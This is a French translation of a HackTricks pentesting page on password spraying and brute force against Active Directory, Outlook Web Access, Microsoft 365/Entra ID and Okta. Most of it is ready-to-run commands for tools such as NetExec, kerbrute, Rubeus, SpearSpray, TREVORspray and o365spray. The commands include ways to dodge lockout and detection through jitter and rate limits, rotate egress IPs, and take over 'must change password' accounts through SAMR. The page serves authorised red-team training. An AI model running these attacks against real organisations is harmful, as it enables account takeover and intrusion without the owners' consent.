# <span class="translation-source-anchor" id="password-spraying--brute-force"></span>Pulvérisation de mots de passe / Force brute

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="password-spraying"></span>**Pulvérisation de mots de passe**

Une fois que vous avez trouvé plusieurs **noms d’utilisateur valides**, vous pouvez essayer les **mots de passe les plus courants** (tenez compte de la politique de mots de passe de l’environnement) avec chacun des utilisateurs découverts.\
Par **défaut**, la **longueur** **minimale** d’un **mot de passe** est de **7**.

Les listes de noms d’utilisateur courants peuvent également être utiles : [https://github.com/insidetrust/statistically-likely-usernames](https://github.com/insidetrust/statistically-likely-usernames)

Notez que vous **pourriez verrouiller certains comptes si vous essayez plusieurs mots de passe erronés** (par défaut, plus de 10).

### <span class="translation-source-anchor" id="get-password-policy"></span>Obtenir la politique de mots de passe

Si vous disposez des identifiants d’un utilisateur ou d’un shell en tant qu’utilisateur du domaine, vous pouvez **obtenir la politique de mots de passe avec** :

```bash
# From Linux
crackmapexec <IP> -u 'user' -p 'password' --pass-pol

enum4linux -u 'username' -p 'password' -P <IP>

rpcclient -U "" -N 10.10.10.10;
rpcclient $>querydominfo

ldapsearch -h 10.10.10.10 -x -b "DC=DOMAIN_NAME,DC=LOCAL" -s sub "*" | grep -m 1 -B 10 pwdHistoryLength

# From Windows
net accounts

(Get-DomainPolicy)."SystemAccess" #From powerview
```

### <span class="translation-source-anchor" id="exploitation-from-linux-or-all"></span>Exploitation depuis Linux (ou tous)

- Utilisation de **crackmapexec** :

```bash
crackmapexec smb <IP> -u users.txt -p passwords.txt
# Local Auth Spray (once you found some local admin pass or hash)
## --local-auth flag indicate to only try 1 time per machine
crackmapexec smb --local-auth 10.10.10.10/23 -u administrator -H 10298e182387f9cab376ecd08491764a0 | grep +
```

- Utiliser **NetExec (successeur de CME)** pour des attaques par pulvérisation de mots de passe ciblées et discrètes sur SMB/WinRM :

```bash
# Optional: generate a hosts entry to ensure Kerberos FQDN resolution
netexec smb <DC_IP> --generate-hosts-file hosts && cat hosts /etc/hosts | sudo sponge /etc/hosts

# Spray a single candidate password against harvested users over SMB
netexec smb <DC_FQDN> -u users.txt -p 'Password123!' \
  --continue-on-success --no-bruteforce --shares

# Validate a hit over WinRM (or use SMB exec methods)
netexec winrm <DC_FQDN> -u <username> -p 'Password123!' -x "whoami"

# Tip: sync your clock before Kerberos-based auth to avoid skew issues
sudo ntpdate <DC_FQDN>
```

- En utilisant [**kerbrute**](https://github.com/ropnop/kerbrute) (Go)

```bash
# Password Spraying
./kerbrute_linux_amd64 passwordspray -d lab.ropnop.com [--dc 10.10.10.10] domain_users.txt Password123
# Brute-Force
./kerbrute_linux_amd64 bruteuser -d lab.ropnop.com [--dc 10.10.10.10] passwords.lst thoffman
```

- [**spray**](https://github.com/Greenwolf/Spray) _**(vous pouvez indiquer le nombre de tentatives pour éviter les verrouillages) :**_<sup>[[3]](#references)</sup>

```bash
spray.sh -smb <targetIP> <usernameList> <passwordList> <AttemptsPerLockoutPeriod> <LockoutPeriodInMinutes> <DOMAIN>
```

- À l’aide de [**kerbrute**](https://github.com/TarlogicSecurity/kerbrute) (Python) - NON RECOMMANDÉ, NE FONCTIONNE PAS TOUJOURS<sup>[[2]](#references)</sup>

```bash
python kerbrute.py -domain jurassic.park -users users.txt -passwords passwords.txt -outputfile jurassic_passwords.txt
python kerbrute.py -domain jurassic.park -users users.txt -password Password123 -outputfile jurassic_passwords.txt
```

- Avec le module `scanner/smb/smb_login` de **Metasploit** :

![Pulvérisation de mots de passe - Force brute : avec le module scanner/smb/smb_login de Metasploit](<../../images/image (745).png>)

- À l’aide de **rpcclient** :<sup>[[6]](#references)</sup>

```bash
# https://www.blackhillsinfosec.com/password-spraying-other-fun-with-rpcclient/
for u in $(cat users.txt); do
    rpcclient -U "$u%Welcome1" -c "getusername;quit" 10.10.10.10 | grep Authority;
done
```

#### <span class="translation-source-anchor" id="from-windows"></span>Depuis Windows

- Avec une version de [Rubeus](https://github.com/Zer1t0/Rubeus) dotée du module brute :

```bash
# with a list of users
.\Rubeus.exe brute /users:<users_file> /passwords:<passwords_file> /domain:<domain_name> /outfile:<output_file>

# check passwords for all users in current domain
.\Rubeus.exe brute /passwords:<passwords_file> /outfile:<output_file>
```

- Avec [**Invoke-DomainPasswordSpray**](https://github.com/dafthack/DomainPasswordSpray/blob/master/DomainPasswordSpray.ps1) (Il peut générer des utilisateurs à partir du domaine par défaut et récupérer la stratégie de mot de passe du domaine, puis limiter les tentatives en conséquence) :<sup>[[4]](#references)</sup>

```bash
Invoke-DomainPasswordSpray -UserList .\users.txt -Password 123456 -Verbose
```

- Avec [**Invoke-SprayEmptyPassword.ps1**](https://github.com/S3cur3Th1sSh1t/Creds/blob/master/PowershellScripts/Invoke-SprayEmptyPassword.ps1)

```
Invoke-SprayEmptyPassword
```

### <span class="translation-source-anchor" id="identify-and-take-over-password-must-change-at-next-logon-accounts-samr"></span>Identifier et prendre le contrôle des comptes « Password must change at next logon » (SAMR)

Une technique peu bruyante consiste à tester un mot de passe inoffensif/vide et à repérer les comptes qui renvoient STATUS_PASSWORD_MUST_CHANGE, ce qui indique que le mot de passe a été expiré de force et peut être modifié sans connaître l’ancien.<sup>[[9]](#references)[[10]](#references)</sup>

Procédure :
- Énumérer les utilisateurs (brute force des RID via SAMR) pour constituer la liste cible :

{{#ref}}
../../network-services-pentesting/pentesting-smb/rpcclient-enumeration.md
{{#endref}}

```bash
# NetExec (null/guest) + RID brute to harvest users
netexec smb <dc_fqdn> -u '' -p '' --rid-brute | awk -F'\\\\| ' '/SidTypeUser/ {print $3}' > users.txt
```

- Effectuez un password spraying avec un mot de passe vide et poursuivez en cas de correspondance pour capturer les comptes qui doivent le modifier à la prochaine ouverture de session :

```bash
# Will show valid, lockout, and STATUS_PASSWORD_MUST_CHANGE among results
netexec smb <DC.FQDN> -u users.txt -p '' --continue-on-success
```

- Pour chaque résultat, changez le mot de passe via SAMR avec le module de NetExec (aucun ancien mot de passe n’est nécessaire lorsque « must change » est défini) :

```bash
# Strong complexity to satisfy policy
env NEWPASS='P@ssw0rd!2025#' ; \
netexec smb <DC.FQDN> -u <User> -p '' -M change-password -o NEWPASS="$NEWPASS"

# Validate and retrieve domain password policy with the new creds
netexec smb <DC.FQDN> -u <User> -p "$NEWPASS" --pass-pol
```

Notes opérationnelles :
- Assurez-vous que l’horloge de votre hôte est synchronisée avec celle du DC avant toute opération basée sur Kerberos : `sudo ntpdate <dc_fqdn>`.
- Un [+] sans (Pwn3d!) dans certains modules (p. ex., RDP/WinRM) signifie que les identifiants sont valides, mais que le compte ne dispose pas des droits de connexion interactive.

## <span class="translation-source-anchor" id="brute-force"></span>Force brute

```bash
legba kerberos --target 127.0.0.1 --username admin --password wordlists/passwords.txt --kerberos-realm example.org
```

### <span class="translation-source-anchor" id="spraying-de-pré-authentification-kerberos-avec-ciblage-ldap-et-limitation-adaptative-tenant-compte-des-pso-spearspray"></span><span class="translation-source-anchor" id="kerberos-pre-auth-spraying-with-ldap-targeting-and-pso-aware-throttling-spearspray"></span>Pulvérisation Kerberos basée sur la pré-authentification, avec ciblage LDAP et limitation tenant compte des PSO (SpearSpray)

La pulvérisation basée sur la pré-authentification Kerberos génère moins de bruit que les tentatives de liaison SMB/NTLM/LDAP et correspond mieux aux stratégies de verrouillage de compte AD. SpearSpray combine le ciblage piloté par LDAP, un moteur de motifs et la prise en compte des stratégies (stratégie de domaine + PSO + marge badPwdCount) afin d’effectuer une pulvérisation précise et sûre. Il peut également marquer les principaux compromis dans Neo4j pour faciliter le parcours des chemins dans BloodHound.<sup>[[1]](#references)</sup>

Idées clés :
- Découverte des utilisateurs LDAP avec pagination et prise en charge de LDAPS, avec possibilité d’utiliser des filtres LDAP personnalisés.
- Filtrage tenant compte de la stratégie de verrouillage du domaine et des PSO afin de conserver une marge configurable de tentatives (seuil) et d’éviter de verrouiller les utilisateurs.
- Validation de la pré-authentification Kerberos à l’aide de liaisons gssapi rapides (génère des événements 4768/4771 sur les contrôleurs de domaine au lieu de 4625).
- Génération de mots de passe par utilisateur basée sur des motifs, à l’aide de variables telles que les noms et des valeurs temporelles dérivées du pwdLastSet de chaque utilisateur.
- Contrôle du débit avec des threads, une temporisation aléatoire et un nombre maximal de requêtes par seconde.
- Intégration facultative à Neo4j pour marquer les utilisateurs compromis dans BloodHound.

Utilisation de base et découverte :

```bash
# List available pattern variables
spearspray -l

# Basic run (LDAP bind over TCP/389)
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local

# LDAPS (TCP/636)
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local --ssl
```

Ciblage et contrôle des motifs :

```bash
# Custom LDAP filter (e.g., target specific OU/attributes)
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local \
  -q "(&(objectCategory=person)(objectClass=user)(department=IT))"

# Use separators/suffixes and an org token consumed by patterns via {separator}/{suffix}/{extra}
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local -sep @-_ -suf !? -x ACME
```

Contrôles de furtivité et de sécurité :

```bash
# Control concurrency, add jitter, and cap request rate
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local -t 5 -j 3,5 --max-rps 10

# Leave N attempts in reserve before lockout (default threshold: 2)
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local -thr 2
```

Enrichissement Neo4j/BloodHound :

```bash
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local -nu neo4j -np bloodhound --uri bolt://localhost:7687
```

Aperçu du système de motifs (patterns.txt):

```text
# Example templates consuming per-user attributes and temporal context
{name}{separator}{year}{suffix}
{month_en}{separator}{short_year}{suffix}
{season_en}{separator}{year}{suffix}
{samaccountname}
{extra}{separator}{year}{suffix}
```

Variables disponibles :
- {name}, {samaccountname}
- Données temporelles tirées du pwdLastSet (ou de whenCreated) de chaque utilisateur : {year}, {short_year}, {month_number}, {month_en}, {season_en}
- Aides à la composition et jeton d’organisation : {separator}, {suffix}, {extra}

Notes opérationnelles :

- Privilégiez les requêtes auprès de l’émulateur PDC avec -dc pour lire les informations les plus fiables sur badPwdCount et les stratégies.
- Les réinitialisations de badPwdCount sont déclenchées à la tentative suivante après la fenêtre d’observation ; utilisez le seuil et le minutage pour rester prudent.
- Les tentatives de pré-authentification Kerberos apparaissent sous les événements 4768/4771 dans la télémétrie du contrôleur de domaine ; utilisez de la gigue et une limitation du débit pour passer inaperçu.

> Conseil : la taille de page LDAP par défaut de SpearSpray est de 200 ; ajustez-la avec -lps au besoin.

## Outlook Web Access

Il existe plusieurs outils pour la **pulvérisation de mots de passe sur Outlook**.

- Avec [MSF Owa_login](https://www.rapid7.com/db/modules/auxiliary/scanner/http/owa_login/)
- Avec [MSF Owa_ews_login](https://www.rapid7.com/db/modules/auxiliary/scanner/http/owa_ews_login/)
- Avec [Ruler](https://github.com/sensepost/ruler) (fiable !)<sup>[[5]](#references)</sup>
- Avec [DomainPasswordSpray](https://github.com/dafthack/DomainPasswordSpray) (PowerShell)
- Avec [MailSniper](https://github.com/dafthack/MailSniper) (PowerShell)

Pour utiliser l’un de ces outils, vous avez besoin d’une liste d’utilisateurs et d’un mot de passe / d’une petite liste de mots de passe à tester par pulvérisation.

```bash
./ruler-linux64 --domain reel2.htb -k brute --users users.txt --passwords passwords.txt --delay 0 --verbose
    [x] Failed: larsson:Summer2020
    [x] Failed: cube0x0:Summer2020
    [x] Failed: a.admin:Summer2020
    [x] Failed: c.cube:Summer2020
    [+] Success: s.svensson:Summer2020
```

## Microsoft 365 / Entra ID

Pour la pulvérisation de mots de passe dans le cloud, identifiez d’abord si le tenant est **géré**, **fédéré** ou **hybride**, car le point de terminaison et le comportement de verrouillage peuvent différer de ceux d’AD local. Dans Microsoft Entra, le **verrouillage intelligent** (Smart Lockout) modifie la façon dont les tentatives répétées consomment le seuil de verrouillage :<sup>[[7]](#references)</sup>

- Répéter le **même mauvais mot de passe** ne fait pas augmenter continuellement le compteur de verrouillage, mais essayer de **nouveaux candidats** le fait.
- Les emplacements **familiers** et **inhabituels** ont des compteurs **distincts**.
- Les tenants utilisant l’**authentification directe (PTA)** ne bénéficient pas du suivi des hachages de mauvais mots de passe ; traitez-les donc davantage comme des cibles classiques sensibles au verrouillage.

En pratique, pulvérisez **un mot de passe par ronde**, espacez suffisamment les rondes et privilégiez les outils capables de découvrir le flux d’authentification réel du tenant avant d’envoyer des tentatives.

- Avec [**TREVORspray**](https://github.com/blacklanternsecurity/TREVORspray), vous pouvez effectuer la reconnaissance du tenant, découvrir le `token_endpoint`, pulvériser `msol`/`adfs`/`owa`/`okta` et faire transiter le trafic par plusieurs adresses IP de sortie :

```bash
# Enumerate tenant info, autodiscover, and the token endpoint
trevorspray --recon corp.com

# Spray against the discovered token endpoint with delay/jitter
trevorspray -u users.txt -p 'Winter2025!' \
  --url https://login.windows.net/<tenant-id>/oauth2/token \
  --delay 5 --jitter 3 --lockout-delay 60

# Round-robin between multiple SSH egress points
trevorspray -u users.txt -p 'Winter2025!' \
  --url https://login.windows.net/<tenant-id>/oauth2/token \
  --ssh root@1.2.3.4 root@4.3.2.1 --delay 5
```

- Avec [**Spray365**](https://github.com/MarkoH17/Spray365), vous pouvez préconstruire un **plan d’exécution** reprenable, randomiser l’ordre d’authentification et imposer un **délai minimal par utilisateur** afin de rester en dehors de la fenêtre de verrouillage :

```bash
# Generate a plan with shuffled auth order and a per-user minimum delay
python3 spray365.py generate normal -ep plan.s365 -d corp.com \
  -u users.txt -pf passwords.txt --delay 30 -mD 1800 \
  -S -rUA

# Execute the plan and abort after observing several lockouts
python3 spray365.py spray -ep plan.s365 -l 5
```

- Avec [**o365spray**](https://github.com/0xZDH/o365spray), vous pouvez valider le locataire, énumérer les utilisateurs avec des modules tels que `onedrive` et effectuer du password spraying via `oauth2` ou `adfs`, tout en limitant les tentatives à **une par utilisateur** pendant chaque période de verrouillage. Si vous disposez déjà d’une API FireProx, transmettez-la avec `--proxy-url` pour répartir les adresses IP sources :

```bash
o365spray --validate --domain corp.com
o365spray --enum -U users.txt --domain corp.com --enum-module onedrive
o365spray --spray -U valid.txt -P passwords.txt --count 1 --lockout 15 --domain corp.com
```

Les techniques récentes des opérateurs s’orientent également vers la **pulvérisation distribuée dans le cloud**. [**TeamFiltration**](https://github.com/Flangvik/TeamFiltration) prend en charge les plages horaires, le mélange des mots de passe, la pulvérisation sur ADFS/M365 et l’exfiltration automatique après authentification. Des abus récents dans le monde réel ont également utilisé l’énumération de comptes via l’**API Microsoft Teams** et la **rotation des régions AWS** afin de répartir les vagues de pulvérisation sur plusieurs zones géographiques d’origine.<sup>[[8]](#references)</sup>

## Google

- [https://github.com/ustayready/CredKing/blob/master/credking.py](https://github.com/ustayready/CredKing/blob/master/credking.py)

## Okta

- [https://github.com/ustayready/CredKing/blob/master/credking.py](https://github.com/ustayready/CredKing/blob/master/credking.py)
- [https://github.com/Rhynorater/Okta-Password-Sprayer](https://github.com/Rhynorater/Okta-Password-Sprayer)
- [https://github.com/knavesec/CredMaster](https://github.com/knavesec/CredMaster)

## <span class="translation-source-anchor" id="references"></span>Références

- [1] [SpearSpray – Améliorer la pulvérisation de mots de passe Active Directory grâce aux renseignements sur les utilisateurs](https://github.com/sikumy/spearspray)
- [2] [TarlogicSecurity/kerbrute – Force brute Kerberos avec Impacket (Python)](https://github.com/TarlogicSecurity/kerbrute)
- [3] [Spray – Un outil de pulvérisation de mots de passe pour les identifiants Active Directory](https://github.com/Greenwolf/Spray)
- [4] [Pulvérisation de mots de passe Active Directory](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/active-directory-password-spraying)
- [5] [Pulvérisation de mots de passe sur Outlook Web Access : shell distant](https://www.ired.team/offensive-security/initial-access/password-spraying-outlook-web-access-remote-shell)
- [6] [Pulvérisation de mots de passe et autres astuces avec RPCCLIENT](https://www.blackhillsinfosec.com/?p=5296)
- [7] [Verrouillage intelligent de Microsoft Entra](https://learn.microsoft.com/en-us/entra/identity/authentication/howto-password-smart-lockout)
- [8] [Proofpoint : des attaquants lancent TeamFiltration : campagne de prise de contrôle de comptes](https://www.proofpoint.com/us/blog/threat-insight/attackers-unleash-teamfiltration-account-takeover-campaign)
- [9] [HTB Sendai – 0xdf : de la pulvérisation à gMSA, puis à DA/SYSTEM](https://0xdf.gitlab.io/2025/08/28/htb-sendai.html)
- [10] [HTB: Baby — LDAP anonyme → pulvérisation de mots de passe → SeBackupPrivilege → administrateur du domaine](https://0xdf.gitlab.io/2025/09/19/htb-baby.html)

{{#include ../../banners/hacktricks-training.md}}
